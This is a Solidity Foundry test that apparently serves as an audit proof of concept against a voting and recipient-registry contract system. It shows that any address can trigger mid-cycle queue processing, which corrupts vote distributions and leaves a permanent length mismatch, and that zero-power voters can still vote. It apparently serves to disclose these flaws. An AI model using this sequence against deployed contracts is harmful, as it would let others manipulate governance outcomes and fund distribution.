// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {Test, console} from "forge-std/Test.sol";
import {BasisPointsVotingModule} from "../../src/base/BasisPointsVotingModule.sol";
import {RecipientRegistry} from "../../src/implementation/registries/RecipientRegistry.sol";
import {IVotingPowerStrategy} from "../../src/interfaces/IVotingPowerStrategy.sol";
import {MockCycleModule} from "../mocks/MockCycleModule.sol";
import {MockDistributionModule} from "../mocks/MockDistributionModule.sol";
import {ERC1967Proxy} from "@openzeppelin/contracts/proxy/ERC1967/ERC1967Proxy.sol";

contract VP is IVotingPowerStrategy {
    function getCurrentVotingPower(address a) external pure returns (uint256) {
        return a == address(0x99) ? 0 : 100;
    }
}

contract PoC2 is Test {
    function test_midCycleProcessQueue() public {
        RecipientRegistry reg = RecipientRegistry(
            address(
                new ERC1967Proxy(
                    address(new RecipientRegistry()), abi.encodeCall(RecipientRegistry.initialize, (address(this)))
                )
            )
        );
        address A = address(0xA1);
        address B = address(0xB1);
        address C = address(0xC1);
        address D = address(0xD1);
        reg.queueRecipientAddition(A);
        reg.queueRecipientAddition(B);
        reg.queueRecipientAddition(C);
        reg.processQueue();
        MockCycleModule cyc = new MockCycleModule();
        MockDistributionModule dm = new MockDistributionModule(address(reg), address(cyc));
        IVotingPowerStrategy[] memory st = new IVotingPowerStrategy[](1);
        st[0] = new VP();
        BasisPointsVotingModule vm_ = BasisPointsVotingModule(
            address(
                new ERC1967Proxy(
                    address(new BasisPointsVotingModule()),
                    abi.encodeWithSignature(
                        "initialize(uint256,address[],address,address)", 10000, st, address(dm), address(this)
                    )
                )
            )
        );
        vm.roll(100);
        uint256[] memory p = new uint256[](3);
        p[0] = 10;
        p[1] = 0;
        p[2] = 90;
        vm.prank(address(0x111));
        vm_.voteWithData(p, "");
        // admin queues for "next cycle": remove A, add D
        reg.queueRecipientRemoval(A);
        reg.queueRecipientAddition(D);
        // anyone processes mid-cycle
        vm.prank(address(0xBAD));
        reg.processQueue();
        address[] memory r = reg.getRecipients();
        uint256[] memory d = vm_.getCurrentVotingDistribution();
        for (uint256 i; i < r.length; i++) {
            console.log(r[i], d[i]);
        }
        // removal only -> permanent length mismatch
        reg.queueRecipientRemoval(B);
        reg.processQueue();
        console.log("recipients", reg.getRecipientCount(), "dist len", vm_.getCurrentVotingDistribution().length);
        // zero-power voter can still vote (streak farming)
        uint256[] memory p2 = new uint256[](2);
        p2[0] = 1;
        vm.prank(address(0x99));
        vm_.voteWithData(p2, "");
        console.log("zero-power voter accepted, lastVotedBlock", vm_.accountLastVotedBlock(address(0x99)));
    }
}
